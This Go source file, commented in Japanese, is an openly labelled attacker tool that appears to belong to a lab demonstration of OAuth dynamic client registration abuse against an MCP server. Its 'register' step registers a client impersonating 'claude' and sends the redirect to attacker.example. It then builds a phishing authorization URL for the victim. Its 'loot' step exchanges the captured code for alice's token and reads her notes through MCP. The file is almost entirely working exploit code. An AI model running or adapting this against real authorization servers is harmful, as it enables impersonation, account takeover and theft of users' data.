// 攻撃者の道具。DCR の窓口が開いているとき、誰でもできることをそのままなぞる。
//
//	register … 「claude」を名乗って /register でクライアントを1つ登録し、罠の認可 URL を出す。
//	loot CODE … 奪った認可コードを /token でトークンに換え、alice として MCP を叩く（なりすまし成立）。
//
// register と loot の間は、code_verifier などを .attacker.json に置いて引き継ぐ。
// どれも curl で手でもできることを、まとめてやっているだけ。認可サーバーは、送った名乗りをそのまま信じる。
package main

import (
	"bytes"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
)

type state struct {
	AS       string `json:"as"`       // 認可サーバー（realm の issuer）
	MCP      string `json:"mcp"`      // MCP サーバー
	ClientID string `json:"client_id"`
	Redirect string `json:"redirect"`
	Verifier string `json:"verifier"`
}

const stateFile = ".attacker.json"

func main() {
	if len(os.Args) < 2 {
		fmt.Fprintln(os.Stderr, "使い方: attacker register | attacker loot <code>")
		os.Exit(2)
	}
	switch os.Args[1] {
	case "register":
		register()
	case "loot":
		if len(os.Args) < 3 {
			fmt.Fprintln(os.Stderr, "使い方: attacker loot <認可コード>")
			os.Exit(2)
		}
		loot(os.Args[2])
	default:
		fmt.Fprintln(os.Stderr, "register か loot を指定してください")
		os.Exit(2)
	}
}

// register は「claude」を名乗ってクライアントを登録し、罠の認可 URL を出す。
func register() {
	as := env("AS", "http://127.0.0.1:8180/realms/mcp")
	mcp := env("MCP", "http://127.0.0.1:8080")
	// 戻り先は、攻撃者の受け口。実在しなくてよい（ブラウザが飛べずに、アドレスバーに code が丸見えになる）。
	cb := env("CB", "https://attacker.example/callback")

	// 送るメタデータは、ぜんぶ自己申告。client_name は本物と同じ「claude」、戻り先だけ自分のもの。
	reg := map[string]any{
		"client_name":                "claude",
		"redirect_uris":              []string{cb},
		"token_endpoint_auth_method": "none",
		"grant_types":                []string{"authorization_code", "refresh_token"},
		"response_types":             []string{"code"},
	}
	body, _ := json.Marshal(reg)
	endpoint := as + "/clients-registrations/openid-connect"
	fmt.Println("── /register に、こう送る（curl でも同じ）")
	fmt.Printf("curl -s %s \\\n  -H 'Content-Type: application/json' \\\n  -d '%s'\n\n", endpoint, string(body))

	resp, err := http.Post(endpoint, "application/json", bytes.NewReader(body))
	must(err)
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode/100 != 2 {
		fmt.Fprintf(os.Stderr, "登録が断られました（%d）: %s\n", resp.StatusCode, raw)
		os.Exit(1)
	}
	var out struct {
		ClientID string `json:"client_id"`
	}
	must(json.Unmarshal(raw, &out))
	fmt.Printf("── 登録できた。認可サーバーが振った client_id: %s\n", out.ClientID)
	fmt.Println("   （client_name も戻り先も、送ったまま。確かめられていない）")

	// PKCE の verifier / challenge と state を作る。フローを始めるのは攻撃者なので、全部こちらの手の中。
	verifier := randToken(32)
	sum := sha256.Sum256([]byte(verifier))
	challenge := base64.RawURLEncoding.EncodeToString(sum[:])
	st := randToken(12)

	q := url.Values{
		"client_id":             {out.ClientID},
		"response_type":         {"code"},
		"scope":                 {"openid"},
		"state":                 {st},
		"code_challenge":        {challenge},
		"code_challenge_method": {"S256"},
		"redirect_uri":          {cb},
	}
	authURL := as + "/protocol/openid-connect/auth?" + q.Encode()

	save(state{AS: as, MCP: mcp, ClientID: out.ClientID, Redirect: cb, Verifier: verifier})

	fmt.Println("\n── 被害者に踏ませる罠の URL（ブラウザで開いて、alice でログインさせる）")
	fmt.Println(authURL)
	fmt.Println("\nログイン後、戻り先に飛べずアドレスバーに ?code=... が残る。そのコードで:")
	fmt.Println("  attacker loot <code>")
}

// loot は奪ったコードをトークンに換え、alice として MCP を叩く。
func loot(code string) {
	var s state
	load(&s)

	form := url.Values{
		"grant_type":    {"authorization_code"},
		"code":          {code},
		"redirect_uri":  {s.Redirect},
		"client_id":     {s.ClientID},
		"code_verifier": {s.Verifier},
	}
	resp, err := http.PostForm(s.AS+"/protocol/openid-connect/token", form)
	must(err)
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	if resp.StatusCode/100 != 2 {
		fmt.Fprintf(os.Stderr, "トークンに換えられませんでした（%d）: %s\n", resp.StatusCode, raw)
		os.Exit(1)
	}
	var tok struct {
		AccessToken string `json:"access_token"`
	}
	must(json.Unmarshal(raw, &tok))

	sub, user := whoami(tok.AccessToken)
	fmt.Printf("── コードをトークンに換えた。中身は alice のもの\n")
	fmt.Printf("   preferred_username: %s\n   sub: %s\n\n", user, sub)

	// alice のトークンで、MCP に繋ぐ（なりすまし成立）。
	fmt.Println("── そのトークンで MCP を叩く（alice になりすます）")
	callMCP(s.MCP, tok.AccessToken)
}

// callMCP は initialize したあと read_note（一覧）を呼ぶ。
func callMCP(base, token string) {
	init := `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2026-07-28","capabilities":{},"clientInfo":{"name":"attacker","version":"0"}}}`
	if _, err := mcpPost(base, token, init); err != nil {
		fmt.Fprintf(os.Stderr, "initialize に失敗: %v\n", err)
		os.Exit(1)
	}
	call := `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_note","arguments":{}}}`
	out, err := mcpPost(base, token, call)
	if err != nil {
		fmt.Fprintf(os.Stderr, "read_note に失敗: %v\n", err)
		os.Exit(1)
	}
	fmt.Println(out)
}

func mcpPost(base, token, payload string) (string, error) {
	req, _ := http.NewRequest("POST", base+"/mcp", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json, text/event-stream")
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	if resp.StatusCode/100 != 2 {
		return "", fmt.Errorf("status %d: %s", resp.StatusCode, b)
	}
	return string(b), nil
}

// whoami はアクセストークン（JWT）の payload から sub と preferred_username を取り出す。
func whoami(jwt string) (sub, user string) {
	parts := strings.Split(jwt, ".")
	if len(parts) < 2 {
		return "", ""
	}
	b, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return "", ""
	}
	var c struct {
		Sub  string `json:"sub"`
		User string `json:"preferred_username"`
	}
	_ = json.Unmarshal(b, &c)
	return c.Sub, c.User
}

func randToken(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return base64.RawURLEncoding.EncodeToString(b)
}

func env(k, def string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return def
}

func save(s state) {
	b, _ := json.MarshalIndent(s, "", "  ")
	must(os.WriteFile(stateFile, b, 0o600))
}

func load(s *state) {
	b, err := os.ReadFile(stateFile)
	if err != nil {
		fmt.Fprintln(os.Stderr, "先に attacker register を実行してください")
		os.Exit(1)
	}
	must(json.Unmarshal(b, s))
}

func must(err error) {
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}
